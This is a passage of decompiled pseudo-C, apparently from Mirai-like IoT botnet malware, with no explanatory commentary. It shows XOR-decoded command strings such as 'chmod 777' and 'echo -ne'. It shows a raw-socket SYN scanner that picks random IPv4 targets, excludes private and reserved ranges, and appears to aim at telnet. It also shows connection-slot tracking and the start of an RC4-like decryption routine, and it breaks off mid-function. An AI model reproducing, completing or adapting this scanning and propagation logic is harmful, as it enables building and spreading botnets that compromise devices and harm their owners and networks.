    iVar21 = FUN_0005d0b8(DAT_00087248,DAT_0008724c * 0x10 + 0x10);
    if (iVar21 != 0) {
      puVar22 = (undefined2 *)(iVar21 + DAT_0008724c * 0x10);
      DAT_00087248 = iVar21;
      *puVar22 = 0x28;
      *(undefined4 *)(puVar22 + 2) = 4;
      *(undefined1 *)(puVar22 + 1) = 1;
      *(int *)(puVar22 + 6) = iVar19;
      puVar22[4] = 0x440;
      DAT_0008724c = DAT_0008724c + 1;
      goto LAB_0004ad80;
    }
    thunk_FUN_0005b784(iVar19);
    iVar19 = thunk_FUN_0005c234(0x5fd);
    if (iVar19 != 0) goto LAB_0004ad90;
LAB_0004ae5c:
    iVar19 = thunk_FUN_0005c234(0x515);
  }
  else {
    uVar20 = 0;
    do {
      *(undefined1 *)(iVar19 + uVar20) = (&DAT_00015fd2)[uVar20 & 3] ^ (&DAT_000103e8)[uVar20];
      uVar20 = uVar20 + 1;
    } while (uVar20 != 0x67c);
    iVar21 = FUN_0005d0b8(DAT_00087248,DAT_0008724c * 0x10 + 0x10);
    if (iVar21 != 0) {
      puVar22 = (undefined2 *)(iVar21 + DAT_0008724c * 0x10);
      DAT_00087248 = iVar21;
      *puVar22 = 8;
      *(undefined4 *)(puVar22 + 2) = 0;
      *(undefined1 *)(puVar22 + 1) = 2;
      *(int *)(puVar22 + 6) = iVar19;
      puVar22[4] = 0x67c;
      DAT_0008724c = DAT_0008724c + 1;
      goto LAB_0004ac34;
    }
    thunk_FUN_0005b784(iVar19);
    iVar19 = thunk_FUN_0005c234(0xdd1);
    if (iVar19 == 0) goto LAB_0004acf0;
LAB_0004ac44:
    uVar20 = 0;
    do {
      *(undefined1 *)(iVar19 + uVar20) = (&DAT_00015fd2)[uVar20 & 3] ^ (&DAT_00011447)[uVar20];
      uVar20 = uVar20 + 1;
    } while (uVar20 != 0xdd0);
    iVar21 = FUN_0005d0b8(DAT_00087248,DAT_0008724c * 0x10 + 0x10);
    if (iVar21 == 0) {
      thunk_FUN_0005b784(iVar19);
      iVar19 = thunk_FUN_0005c234(0x441);
      goto joined_r0x0004acfc;
    }
    puVar22 = (undefined2 *)(iVar21 + DAT_0008724c * 0x10);
    DAT_00087248 = iVar21;
    *puVar22 = 8;
    *(undefined4 *)(puVar22 + 2) = 0;
    *(undefined1 *)(puVar22 + 1) = 1;
    *(int *)(puVar22 + 6) = iVar19;
    puVar22[4] = 0xdd0;
    DAT_0008724c = DAT_0008724c + 1;
    iVar19 = thunk_FUN_0005c234(0x441);
    if (iVar19 != 0) goto LAB_0004ad00;
LAB_0004ad80:
    iVar19 = thunk_FUN_0005c234(0x5fd);
    if (iVar19 == 0) goto LAB_0004ae5c;
LAB_0004ad90:
    uVar20 = 0;
    do {
      *(undefined1 *)(iVar19 + uVar20) = (&DAT_00015fd2)[uVar20 & 3] ^ (&DAT_00010e4a)[uVar20];
      uVar20 = uVar20 + 1;
    } while (uVar20 != 0x5fc);
    iVar21 = FUN_0005d0b8(DAT_00087248,DAT_0008724c * 0x10 + 0x10);
    if (iVar21 == 0) {
      thunk_FUN_0005b784(iVar19);
      iVar19 = thunk_FUN_0005c234(0x515);
    }
    else {
      puVar22 = (undefined2 *)(iVar21 + DAT_0008724c * 0x10);
      DAT_00087248 = iVar21;
      *puVar22 = 0x28;
      *(undefined4 *)(puVar22 + 2) = 5;
      *(undefined1 *)(puVar22 + 1) = 1;
      *(int *)(puVar22 + 6) = iVar19;
      puVar22[4] = 0x5fc;
      DAT_0008724c = DAT_0008724c + 1;
      iVar19 = thunk_FUN_0005c234(0x515);
    }
  }
  if (iVar19 != 0) {
    uVar20 = 0;
    do {
      *(undefined1 *)(iVar19 + uVar20) = (&DAT_00015fd2)[uVar20 & 3] ^ (&DAT_00015abd)[uVar20];
      uVar20 = uVar20 + 1;
    } while (uVar20 != 0x514);
    iVar21 = FUN_0005d0b8(DAT_00087248,DAT_0008724c * 0x10 + 0x10);
    if (iVar21 == 0) {
      thunk_FUN_0005b784(iVar19);
      iVar19 = thunk_FUN_0005c234(0x3e5);
      goto joined_r0x0004aefc;
    }
    puVar22 = (undefined2 *)(iVar21 + DAT_0008724c * 0x10);
    DAT_00087248 = iVar21;
    *puVar22 = 0x28;
    *(undefined4 *)(puVar22 + 2) = 7;
    *(undefined1 *)(puVar22 + 1) = 1;
    *(int *)(puVar22 + 6) = iVar19;
    puVar22[4] = 0x514;
    DAT_0008724c = DAT_0008724c + 1;
  }
  iVar19 = thunk_FUN_0005c234(0x3e5);
joined_r0x0004aefc:
  if (iVar19 != 0) {
    uVar20 = 0;
    do {
      *(undefined1 *)(iVar19 + uVar20) = (&DAT_00015fd2)[uVar20 & 3] ^ (&DAT_00010a65)[uVar20];
      uVar20 = uVar20 + 1;
    } while (uVar20 != 0x3e4);
    iVar21 = FUN_0005d0b8(DAT_00087248,DAT_0008724c * 0x10 + 0x10);
    if (iVar21 == 0) {
      thunk_FUN_0005b784(iVar19);
    }
    else {
      puVar22 = (undefined2 *)(iVar21 + DAT_0008724c * 0x10);
      DAT_00087248 = iVar21;
      *puVar22 = 0x27;
      *(undefined4 *)(puVar22 + 2) = 0;
      *(undefined1 *)(puVar22 + 1) = 1;
      *(int *)(puVar22 + 6) = iVar19;
      puVar22[4] = 0x3e4;
      DAT_0008724c = DAT_0008724c + 1;
    }
  }
  DAT_00083c00 = FUN_0005df3c();
  if ((0 < DAT_00083c00) || (DAT_00083c00 == -1)) {
    return;
  }
  uVar20 = FUN_00052090();
  uVar97 = FUN_00063720();
  DAT_000872ac = (int)((ulonglong)uVar97 >> 0x20);
  DAT_000872a8 = (uint)uVar97;
  iVar19 = 0x200;
  DAT_00087254 = FUN_0005b388(0x200,0x444);
  puVar23 = (undefined4 *)(DAT_00087254 + 0xc);
  do {
    puVar23[-3] = 0xffffffff;
    iVar19 = iVar19 + -1;
    *puVar23 = 0;
    puVar23 = puVar23 + 0x111;
  } while (iVar19 != 0);
  iVar19 = FUN_0005ddb4(2,3,6);
  DAT_00083c04 = iVar19;
  if (iVar19 != -1) {
    uVar24 = FUN_0005b224(iVar19,3,0);
    FUN_0005b224(iVar19,4,uVar24 | 0x800);
    local_127c = 1;
    iVar19 = FUN_0005dcb4(DAT_00083c04,0,3,&local_127c,4);
    if (iVar19 == 0) {
      local_197c = DAT_000872c8;
      uVar24 = DAT_000872b8;
      uVar65 = DAT_000872d0;
      uVar71 = DAT_000872c0;
      uVar79 = DAT_000872c4;
      uVar92 = DAT_000872cc;
      uVar86 = DAT_000872bc;
      uVar88 = DAT_000872d4;
      do {
        uVar75 = uVar71 ^ uVar65;
        uVar67 = uVar92 ^ uVar86;
        uVar92 = uVar67 ^ (uVar79 << 0x11 | uVar71 >> 0xf);
        uVar64 = uVar79 ^ uVar88;
        uVar87 = uVar75 ^ uVar24;
        uVar88 = uVar75 << 0xd | uVar64 >> 0x13;
        uVar75 = uVar64 << 0xd | uVar75 >> 0x13;
        uVar86 = uVar64 ^ uVar86;
        uVar79 = uVar67 ^ uVar79;
        uVar67 = local_197c ^ uVar24;
        uVar64 = uVar65 + uVar24;
        local_197c = uVar67 ^ uVar71 << 0x11;
        uVar76 = uVar64 & 0xffff;
        uVar71 = uVar67 ^ uVar71;
        uVar67 = FUN_0005dbe8(uVar76);
        uVar24 = uVar87;
        uVar65 = uVar75;
      } while (uVar67 < 0x400);
      DAT_00087330 = CONCAT11(DAT_00087330._1_1_,0x45);
      DAT_00087332 = FUN_0005db10(0x28);
      DAT_00087338 = 0x640;
      DAT_00087334 = (short)uVar75 + (short)uVar87;
      uVar88 = uVar79 ^ uVar88;
      uVar89 = uVar92 ^ uVar86 ^ (uVar79 << 0x11 | uVar71 >> 0xf) ^ uVar88 ^ uVar86;
      uVar79 = uVar92 ^ uVar86 ^ uVar79;
      uVar67 = FUN_0005db10(0x17);
      puVar16 = PTR_DAT_0001602c;
      uVar15 = DAT_00016028;
      uVar14 = DAT_00016024;
      uVar13 = DAT_00016020;
      uVar12 = DAT_00016010;
      uVar11 = DAT_00015650;
      uVar10 = DAT_00015648;
      uVar9 = s__f____chmod_777_000154e0._8_8_;
      uVar8 = s__f____chmod_777_000154e0._0_8_;
      uVar7 = s__f____cd_000154d0._0_8_;
      uVar6 = s_echo__ne___000154b0._0_8_;
      uVar97 = CONCAT44(DAT_000872ac,DAT_000872a8);
      uVar75 = uVar71 ^ uVar75;
      uVar93 = uVar75 ^ uVar87;
      uVar65 = local_197c ^ uVar87 ^ uVar71;
      uVar71 = local_197c ^ uVar87 ^ uVar71 << 0x11 ^ uVar93;
      DAT_000872c0 = uVar71 ^ uVar65;
      uVar24 = uVar88 << 0xd | uVar75 >> 0x13;
      uVar92 = uVar79 ^ (uVar75 << 0xd | uVar88 >> 0x13);
      uVar75 = uVar65 ^ uVar24;
      DAT_000872c8 = uVar71 ^ uVar65 << 0x11;
      DAT_000872d4 = uVar75 << 0xd | uVar92 >> 0x13;
      DAT_000872bc = uVar92 ^ uVar88 ^ uVar86;
      DAT_000872b8 = uVar75 ^ uVar93;
      DAT_000872d0 = uVar92 << 0xd | uVar75 >> 0x13;
      DAT_000872cc = uVar89 ^ (uVar79 << 0x11 | uVar65 >> 0xf);
      DAT_00087352 = (short)uVar24 + (short)uVar93;
      DAT_00087350 = DAT_00087350 & 0xff5f | 0x250;
      uVar24 = 0;
      uVar65 = 0;
      uVar71 = 0;
      uVar92 = 0;
      uVar4 = (undefined2)uVar67;
      DAT_00087344 = (ushort)uVar64;
      DAT_000872c4 = uVar89 ^ uVar79;
      DAT_00087346 = uVar4;
      do {
        do {
          DAT_000872ac = (int)((ulonglong)uVar97 >> 0x20);
          DAT_000872a8 = (uint)uVar97;
          local_127c = 0;
          if ((int)DAT_00087258 < 0x200) {
            iVar19 = 0x200 - (int)DAT_00087258;
            iVar21 = FUN_0005db10(0x14);
            do {
              uStack_126f = 0;
              cStack_1270 = '\0';
              local_126c = 0;
              uVar64 = DAT_000872c8 ^ DAT_000872b8;
              DAT_000872c8 = uVar64 ^ DAT_000872c0 << 0x11;
              DAT_00087334 = (short)DAT_000872d0 + (short)DAT_000872b8;
              uVar88 = DAT_000872c0 ^ DAT_000872d0;
              uVar86 = DAT_000872c4 ^ DAT_000872d4;
              DAT_000872d4 = uVar88 << 0xd | uVar86 >> 0x13;
              uVar79 = DAT_000872cc ^ DAT_000872bc;
              DAT_000872cc = uVar79 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
              DAT_000872bc = uVar86 ^ DAT_000872bc;
              DAT_000872c4 = uVar79 ^ DAT_000872c4;
              DAT_000872c0 = uVar64 ^ DAT_000872c0;
              uVar79 = uVar88 ^ DAT_000872b8;
              uVar86 = uVar86 << 0xd | uVar88 >> 0x13;
              do {
                do {
                  uVar75 = DAT_000872c0 ^ uVar86;
                  uVar64 = DAT_000872cc ^ DAT_000872bc;
                  DAT_000872cc = uVar64 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
                  uVar88 = DAT_000872c4 ^ DAT_000872d4;
                  DAT_000872c4 = uVar64 ^ DAT_000872c4;
                  DAT_000872d4 = uVar75 << 0xd | uVar88 >> 0x13;
                  DAT_000872d0 = uVar88 << 0xd | uVar75 >> 0x13;
                  DAT_000872b8 = uVar75 ^ uVar79;
                  uVar75 = DAT_000872c8 ^ uVar79;
                  uVar64 = uVar86 + uVar79;
                  DAT_000872c8 = uVar75 ^ DAT_000872c0 << 0x11;
                  DAT_000872bc = uVar88 ^ DAT_000872bc;
                  DAT_000872c0 = uVar75 ^ DAT_000872c0;
                  uVar88 = uVar64 & 0xff;
                  uVar79 = DAT_000872b8;
                  uVar86 = DAT_000872d0;
                } while (uVar88 == 0);
              } while ((((((uVar88 == 10) || (uVar88 == 0x7f)) ||
                         (uVar75 = uVar64 * 0x10000 >> 0x18, (uVar64 & 0xf0ff) == 0x10ac)) ||
                        ((uVar88 == 0xc0 && uVar75 == 0xa8 ||
                         ((uVar88 == 100 && (uVar75 - 0x40 < 0x3f)))))) || (0xdf < uVar88)) ||
                      (((uVar64 & 0xfeff) == 0x12c6 || (uVar88 == 0xa9 && uVar75 == 0xfe))));
              DAT_0008733c = uVar20;
              uVar79 = FUN_0005db08(uVar64 * 0x1000000 | (uVar64 >> 8 & 0xff) << 0x10 |
                                    (uVar64 >> 0x10 & 0xff) << 8 | uVar64 >> 0x18);
              DAT_0008733a = 0;
              DAT_00087340 = uVar79;
              iVar25 = FUN_0005dbe8(DAT_00087330);
              iVar26 = FUN_0005dbe8(DAT_00087332);
              iVar27 = FUN_0005dbe8(DAT_00087334);
              iVar28 = FUN_0005dbe8(DAT_00087336);
              iVar29 = FUN_0005dbe8(DAT_00087338);
              iVar30 = FUN_0005dbe8(DAT_0008733a);
              iVar31 = FUN_0005dbe8(DAT_0008733c & 0xffff);
              iVar32 = FUN_0005dbe8(DAT_0008733c._2_2_);
              iVar33 = FUN_0005dbe8(DAT_00087340 & 0xffff);
              iVar34 = FUN_0005dbe8(DAT_00087340._2_2_);
              uVar86 = iVar25 + iVar26 + iVar27 + iVar28 + iVar29 + iVar30 + iVar31 + iVar32 +
                       iVar33 + iVar34;
              if (0xffff < uVar86) {
                do {
                  uVar86 = (uVar86 >> 0x10) + (uVar86 & 0xffff);
                } while (uVar86 >> 0x10 != 0);
              }
              DAT_0008733a = ~(ushort)uVar86;
              uVar64 = (uint)DAT_00087344;
              uVar75 = (uint)DAT_0008734c;
              uVar87 = (uint)DAT_00087350;
              uVar86 = (uint)DAT_0008734e;
              uVar88 = (uint)DAT_00087352;
              uVar89 = (uint)DAT_00087356;
              DAT_00087346 = uVar4;
              DAT_00087348 = uVar79;
              iVar25 = FUN_0005db10(DAT_00087338._1_1_);
              uVar86 = uVar67 + (uVar79 >> 0x10) + (uVar79 & 0xffff) + iVar21 + (uVar20 >> 0x10) +
                       (uVar20 & 0xffff) + uVar64 + (uVar79 & 0xffff) + (uVar79 >> 0x10) + uVar75 +
                       uVar86 + uVar87 + uVar88 + uVar89 + iVar25;
              if (0xffff < uVar86) {
                do {
                  uVar86 = (uVar86 >> 0x10) + (uVar86 & 0xffff);
                } while (uVar86 >> 0x10 != 0);
              }
              DAT_00087354 = ~(ushort)uVar86;
              local_1278[0] = '\x02';
              local_1278[1] = '\0';
              local_1278._2_2_ = uVar4;
              uStack_1274 = uVar79;
              FUN_0005dc84(DAT_00083c04,&DAT_00087330,0x28,0x4000,local_1278,0x10);
              uVar97 = CONCAT44(DAT_000872ac,DAT_000872a8);
              local_127c = local_127c + 1;
            } while (local_127c < iVar19);
          }
          DAT_00087250 = 0;
LAB_0004b6e0:
          puVar81 = (uint *)(auStack_1868 + 2);
          while( true ) {
            DAT_000872ac = (int)((ulonglong)uVar97 >> 0x20);
            DAT_000872a8 = (uint)uVar97;
            uVar79 = FUN_0005dc20(DAT_00083c04,puVar81,0x5ea,0x40,0,0);
            iVar19 = DAT_00087254;
            if ((int)uVar79 < 1) break;
            uVar97 = CONCAT44(DAT_000872ac,DAT_000872a8);
            if (0x27 < uVar79) {
              uVar79 = local_1856;
              if (local_1856 == uVar20) {
                uVar79 = (uint)local_185d;
              }
              uVar97 = CONCAT44(DAT_000872ac,DAT_000872a8);
              if (local_1856 == uVar20 && uVar79 == 6) {
                uVar79 = (uint)local_1852;
                bVar95 = uVar79 == uVar67;
                if (bVar95) {
                  uVar79 = (uint)local_1850;
                }
                uVar97 = CONCAT44(DAT_000872ac,DAT_000872a8);
                if (((bVar95 && uVar79 == uVar76) &&
                    (uVar97 = CONCAT44(DAT_000872ac,DAT_000872a8), (local_1846 & 0x1700) == 0x1200))
                   && (uVar97 = CONCAT44(DAT_000872ac,DAT_000872a8), DAT_00087250 < 0x200)) {
                  piVar72 = (int *)(DAT_00087250 * 0x444 + DAT_00087254 + 0xc);
                  iVar21 = DAT_00087250;
                  do {
                    if (*piVar72 == 0) {
                      piVar80 = (int *)(iVar21 * 0x444 + DAT_00087254);
                      DAT_00087250 = iVar21;
                      *(undefined2 *)(piVar80 + 0x10e) = 0x100;
                      piVar80[0x107] = 0;
                      piVar80[0x108] = 0;
                      uVar86 = DAT_000872d0;
                      uVar79 = DAT_000872b8;
                      uVar88 = DAT_000872c0 ^ DAT_000872d0;
                      uVar64 = DAT_000872c4 ^ DAT_000872d4;
                      uVar75 = DAT_000872c8 ^ DAT_000872b8;
                      DAT_000872c8 = uVar75 ^ DAT_000872c0 << 0x11;
                      DAT_000872d0 = uVar64 << 0xd | uVar88 >> 0x13;
                      DAT_000872d4 = uVar88 << 0xd | uVar64 >> 0x13;
                      uVar87 = DAT_000872cc ^ DAT_000872bc;
                      DAT_000872cc = uVar87 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
                      DAT_000872c4 = uVar87 ^ DAT_000872c4;
                      DAT_000872b8 = uVar88 ^ DAT_000872b8;
                      DAT_000872bc = uVar64 ^ DAT_000872bc;
                      DAT_000872c0 = uVar75 ^ DAT_000872c0;
                      piVar80[0x10f] = 0;
                      piVar80[2] = (uVar86 + uVar79 & 0xf) + 0xf;
                      *(undefined2 *)(piVar80 + 5) = uVar4;
                      piVar80[4] = local_185a;
                      uStack_126f = 0;
                      cStack_1270 = '\0';
                      local_126c = 0;
                      if (*(int *)(iVar19 + iVar21 * 0x444) != -1) {
                        FUN_00063784();
                      }
                      iVar19 = FUN_0005ddb4(2,1,0);
                      *piVar80 = iVar19;
                      uVar97 = CONCAT44(DAT_000872ac,DAT_000872a8);
                      if (iVar19 != -1) {
                        FUN_00061b28(piVar80 + 6,0,0x404);
                        piVar80[0x109] = uVar24;
                        piVar80[0x10a] = uVar65;
                        piVar80[0x10d] = uVar71;
                        piVar80[0x10e] = uVar92;
                        piVar80[0x10d] = 0;
                        uVar79 = FUN_0005b224(iVar19,3,0);
                        FUN_0005b224(iVar19,4,uVar79 | 0x800);
                        *piVar72 = 1;
                        local_1278._2_2_ = (undefined2)piVar80[5];
                        piVar80[1] = DAT_000872a8;
                        uStack_1274 = piVar80[4];
                        local_1278[0] = '\x02';
                        local_1278[1] = '\0';
                        FUN_0005da54(*piVar80,local_1278);
                        uVar97 = CONCAT44(DAT_000872ac,DAT_000872a8);
                      }
                      goto LAB_0004b6e0;
                    }
                    iVar21 = iVar21 + 1;
                    piVar72 = piVar72 + 0x111;
                    uVar97 = CONCAT44(DAT_000872ac,DAT_000872a8);
                  } while (iVar21 != 0x200);
                }
              }
            }
          }
          uVar97 = FUN_00063720();
          iVar21 = 0;
          iVar25 = 0x200;
          local_1968[0] = uVar24;
          local_1968[1] = uVar65;
          uVar79 = 0;
          local_1958 = uVar24;
          uStack_1954 = uVar65;
          local_18d8 = uVar24;
          uStack_18d4 = uVar65;
          local_1948 = uVar24;
          uStack_1944 = uVar65;
          local_18c8 = uVar24;
          uStack_18c4 = uVar65;
          local_1938 = uVar24;
          uStack_1934 = uVar65;
          local_18b8 = uVar24;
          uStack_18b4 = uVar65;
          local_1928 = uVar24;
          uStack_1924 = uVar65;
          local_18a8 = uVar24;
          uStack_18a4 = uVar65;
          local_1918 = uVar24;
          uStack_1914 = uVar65;
          local_1898 = uVar24;
          uStack_1894 = uVar65;
          local_1908 = uVar24;
          uStack_1904 = uVar65;
          local_1888 = uVar24;
          uStack_1884 = uVar65;
          puVar43 = &local_1878;
          DAT_00087258 = (uint *)0x0;
          local_1878 = uVar24;
          uStack_1874 = uVar65;
          auStack_1868 = (undefined1  [4])uVar71;
          uStack_1864 = uVar92;
          local_18f8 = uVar24;
          uStack_18f4 = uVar65;
          local_18e8[0] = uVar71;
          local_18e8[1] = uVar92;
          iVar19 = DAT_00087254;
          do {
            DAT_000872ac = (int)((ulonglong)uVar97 >> 0x20);
            DAT_000872a8 = (uint)uVar97;
            uVar86 = *(uint *)(iVar19 + iVar21);
            if (uVar86 != 0xffffffff) {
              puVar81 = (uint *)(iVar19 + iVar21);
              puVar43 = (uint *)puVar81[3];
            }
            if (uVar86 != 0xffffffff && puVar43 != (uint *)0x0) {
              uVar88 = puVar81[1];
              uVar64 = puVar81[2];
              iVar27 = DAT_000872ac - (((int)uVar88 >> 0x1f) + (uint)(DAT_000872a8 < uVar88));
              bVar95 = uVar64 < DAT_000872a8 - uVar88;
              iVar26 = (int)uVar64 >> 0x1f;
              if ((int)(iVar26 - (iVar27 + (uint)bVar95)) < 0 ==
                  (SBORROW4(iVar26,iVar27) != SBORROW4(iVar26 - iVar27,(uint)bVar95))) {
                puVar68 = local_18e8;
                if (puVar43 == (uint *)0x1) {
                  puVar68 = local_1968;
                }
                puVar81 = (uint *)(puVar68[uVar86 >> 5] | 1 << (uVar86 & 0x1f));
                puVar68[uVar86 >> 5] = (uint)puVar81;
                puVar43 = (uint *)((int)DAT_00087258 + 1);
                DAT_00087258 = puVar43;
                if ((int)uVar79 < (int)uVar86) {
                  uVar79 = uVar86;
                }
              }
              else {
                iVar26 = iVar19;
                if (-1 < (int)uVar86) {
                  FUN_00063784();
                  uVar97 = CONCAT44(DAT_000872ac,DAT_000872a8);
                  puVar43 = extraout_r1;
                  iVar26 = DAT_00087254;
                }
                DAT_000872ac = (int)((ulonglong)uVar97 >> 0x20);
                DAT_000872a8 = (uint)uVar97;
                if (puVar81[0x109] != 0) {
                  thunk_FUN_0005b784();
                  uVar97 = CONCAT44(DAT_000872ac,DAT_000872a8);
                  puVar81[0x109] = 0;
                  puVar81[0x10a] = 0;
                  puVar81[0x10b] = 0;
                  puVar43 = extraout_r1_00;
                }
                DAT_000872ac = (int)((ulonglong)uVar97 >> 0x20);
                DAT_000872a8 = (uint)uVar97;
                if (puVar81[0x10f] != 0) {
                  thunk_FUN_0005b784();
                  uVar97 = CONCAT44(DAT_000872ac,DAT_000872a8);
                  puVar81[0x10f] = 0;
                  *(undefined1 *)(puVar81 + 0x10e) = 0;
                  puVar43 = extraout_r1_01;
                }
                DAT_000872ac = (int)((ulonglong)uVar97 >> 0x20);
                DAT_000872a8 = (uint)uVar97;
                *(undefined4 *)(iVar19 + iVar21) = 0xffffffff;
                uVar97 = CONCAT44(DAT_000872ac,DAT_000872a8);
                puVar81[3] = 0;
                iVar19 = iVar26;
              }
            }
            DAT_000872ac = (int)((ulonglong)uVar97 >> 0x20);
            DAT_000872a8 = (uint)uVar97;
            iVar21 = iVar21 + 0x444;
            iVar25 = iVar25 + -1;
          } while (iVar25 != 0);
        } while (DAT_00087258 == (uint *)0x0);
        FUN_0005e440(uVar79 + 1,local_18e8,local_1968);
        local_19d0 = 0;
        local_19d4 = 0x1c;
        iVar19 = 0;
        local_19d8 = 0x1b;
        do {
          puVar43 = (uint *)(DAT_00087254 + iVar19 * 0x444);
          uVar79 = *puVar43;
          if (uVar79 != 0xffffffff) {
            puVar68 = (uint *)(iVar19 * 0x444 + DAT_00087254);
            puVar69 = puVar68 + 3;
            if (*puVar69 != 0) {
              local_19a4 = puVar81;
              if ((local_1968[uVar79 >> 5] & 1 << (uVar79 & 0x1f)) == 0) {
                if ((local_18e8[uVar79 >> 5] & 1 << (uVar79 & 0x1f)) != 0) {
                  puVar44 = puVar68 + 0x107;
                  puVar45 = puVar68 + 0x10e;
                  puVar46 = puVar68 + 0x10b;
                  puVar47 = puVar68 + 0x10a;
                  puVar48 = puVar68 + 0x109;
                  puVar49 = puVar68 + 0x10f;
                  puVar50 = puVar68 + 0x108;
                  puVar51 = puVar68 + 0x110;
                  puVar52 = puVar68 + 4;
                  puVar53 = puVar68 + 5;
                  puVar54 = puVar68 + 1;
                  puVar55 = puVar68 + 7;
                  puVar56 = puVar68 + 6;
                  iVar21 = DAT_00087254 + local_19d8;
                  iVar25 = DAT_00087254 + local_19d4;
                  iVar26 = DAT_00087254 + local_19d0;
                  piVar72 = (int *)FUN_0005b1c0();
LAB_0004bd80:
                  if (*puVar56 == 0x400) {
                    FUN_000617c4(puVar55,puVar68 + 0x47,0x300);
                    *puVar56 = 0x300;
                  }
                  *piVar72 = 0;
                  uVar88 = *puVar56;
                  uVar86 = *puVar69;
                  uVar79 = FUN_0005dbf0(*puVar43,(char *)((int)puVar55 + uVar88),0x400 - uVar88,
                                        0x4000);
                  if ((uVar86 == 8) || ((int)uVar79 < 1)) {
                    if (uVar79 != 0) goto LAB_0004bf20;
                    *piVar72 = 0x68;
                  }
                  else {
                    uVar86 = 0;
                    if (0xf < uVar79) {
                      uVar86 = uVar79 & 0xfffffff0;
                      uVar64 = 0;
                      do {
                        iVar27 = iVar26 + uVar88 + uVar64;
                        uVar64 = uVar64 + 0x10;
                        auVar96 = VectorCompareEqual(*(undefined1 (*) [16])(iVar27 + 0x1c),0,1);
                        if ((auVar96 & (undefined1  [16])0x1) != (undefined1  [16])0x0) {
                          (*(undefined1 (*) [16])(iVar27 + 0x1c))[0] = 0x41;
                        }
                        if ((auVar96 & (undefined1  [16])0x100) != (undefined1  [16])0x0) {
                          *(undefined1 *)(iVar27 + 0x1d) = 0x41;
                        }
                        if ((auVar96 & (undefined1  [16])0x10000) != (undefined1  [16])0x0) {
                          *(undefined1 *)(iVar27 + 0x1e) = 0x41;
                        }
                        if ((auVar96 & (undefined1  [16])0x1000000) != (undefined1  [16])0x0) {
                          *(undefined1 *)(iVar27 + 0x1f) = 0x41;
                        }
                        if ((auVar96 & (undefined1  [16])0x100000000) != (undefined1  [16])0x0) {
                          *(undefined1 *)(iVar27 + 0x20) = 0x41;
                        }
                        if ((auVar96 & (undefined1  [16])0x10000000000) != (undefined1  [16])0x0) {
                          *(undefined1 *)(iVar27 + 0x21) = 0x41;
                        }
                        if ((auVar96 & (undefined1  [16])0x1000000000000) != (undefined1  [16])0x0)
                        {
                          *(undefined1 *)(iVar27 + 0x22) = 0x41;
                        }
                        if ((auVar96 & (undefined1  [16])0x100000000000000) != (undefined1  [16])0x0
                           ) {
                          *(undefined1 *)(iVar27 + 0x23) = 0x41;
                        }
                        if ((auVar96 & (undefined1  [16])0x1) != (undefined1  [16])0x0) {
                          *(undefined1 *)(iVar27 + 0x24) = 0x41;
                        }
                        if ((auVar96 & (undefined1  [16])0x100) != (undefined1  [16])0x0) {
                          *(undefined1 *)(iVar27 + 0x25) = 0x41;
                        }
                        if ((auVar96 & (undefined1  [16])0x10000) != (undefined1  [16])0x0) {
                          *(undefined1 *)(iVar27 + 0x26) = 0x41;
                        }
                        if ((auVar96 & (undefined1  [16])0x1000000) != (undefined1  [16])0x0) {
                          *(undefined1 *)(iVar27 + 0x27) = 0x41;
                        }
                        if ((auVar96 & (undefined1  [16])0x100000000) != (undefined1  [16])0x0) {
                          *(undefined1 *)(iVar27 + 0x28) = 0x41;
                        }
                        if ((auVar96 & (undefined1  [16])0x10000000000) != (undefined1  [16])0x0) {
                          *(undefined1 *)(iVar27 + 0x29) = 0x41;
                        }
                        local_19a4 = (uint *)(uint)auVar96[0xf];
                        if ((auVar96 & (undefined1  [16])0x1000000000000) != (undefined1  [16])0x0)
                        {
                          *(undefined1 *)(iVar27 + 0x2a) = 0x41;
                        }
                        if ((auVar96 & (undefined1  [16])0x100000000000000) != (undefined1  [16])0x0
                           ) {
                          *(undefined1 *)(iVar27 + 0x2b) = 0x41;
                        }
                      } while (uVar86 != uVar64);
                      if (uVar79 == uVar86) goto LAB_0004bf20;
                    }
                    iVar27 = uVar79 - uVar86;
                    pcVar57 = (char *)(iVar25 + uVar86 + uVar88);
                    do {
                      if (*pcVar57 == '\0') {
                        *pcVar57 = 'A';
                      }
                      pcVar57 = pcVar57 + 1;
                      iVar27 = iVar27 + -1;
                    } while (iVar27 != 0);
LAB_0004bf20:
                    uVar86 = DAT_000872a8;
                    if (uVar79 != 0xffffffff && (int)(uVar79 + 1) < 0 == SCARRY4(uVar79,1)) {
                      uVar79 = *puVar56 + uVar79;
                      *puVar56 = uVar79;
                      *puVar54 = uVar86;
LAB_0004bf8c:
                      puVar23 = DAT_0008723c;
                      uVar86 = *puVar69;
                      puVar81 = local_19a4;
                      if (10 < uVar86 - 2) goto LAB_00050fd8;
                      switch(uVar86) {
                      case 2:
                        if (*(char *)((int)DAT_0008723c + 0x18e) != '\0') {
                          FUN_00039b20(local_1278);
                          pbVar91 = (byte *)puVar23[0x62];
                          uVar86 = (uint)*(ushort *)(puVar23 + 99);
                          FUN_00036ff0(&local_278,local_1278,0x100);
                          if (uVar86 != 0) {
                            iVar27 = 0;
                            uVar88 = 0;
                            iVar28 = 0;
                            uVar79 = 1;
                            do {
                              uVar64 = (uVar79 >> 0x1f | uVar79 << 1) ^ 0xd800a4;
                              if (-1 < (int)uVar79) {
                                uVar64 = uVar79 >> 0x1f | uVar79 << 1;
                              }
                              uVar86 = uVar86 - 1;
                              iVar27 = (iVar27 + 1) % 0x100;
                              bVar42 = *(byte *)((int)&local_278 + iVar27);
                              uVar88 = bVar42 + uVar88;
                              sVar1 = (short)iVar27 + ((ushort)uVar88 & 0xff);
                              iVar29 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                     0xff) & 0xff00));
                              bVar62 = *(byte *)((int)&local_278 + iVar29);
                              *(undefined1 *)((int)&local_278 + iVar27) =
                                   *(undefined1 *)((int)&local_278 + (uVar88 & 0xff));
                              iVar28 = (uint)bVar62 + iVar28;
                              *(byte *)((int)&local_278 + (uVar88 & 0xff)) = bVar42;
                              uVar75 = *(byte *)((int)&local_278 +
                                                ((uint)*(byte *)((int)&local_278 +
                                                                (iVar28 + uVar88 & 0xff)) +
                                                 (uint)*(byte *)((int)&local_278 + iVar29) & 0xff))
                                       ^ uVar64;
                              uVar79 = uVar75 & 0xff;
                              local_19a4 = (uint *)((uint)*pbVar91 ^ uVar79 >> 4);
                              *pbVar91 = (byte)local_19a4 ^
                                         ((byte)(uVar75 << 3) | (byte)(uVar79 >> 5));
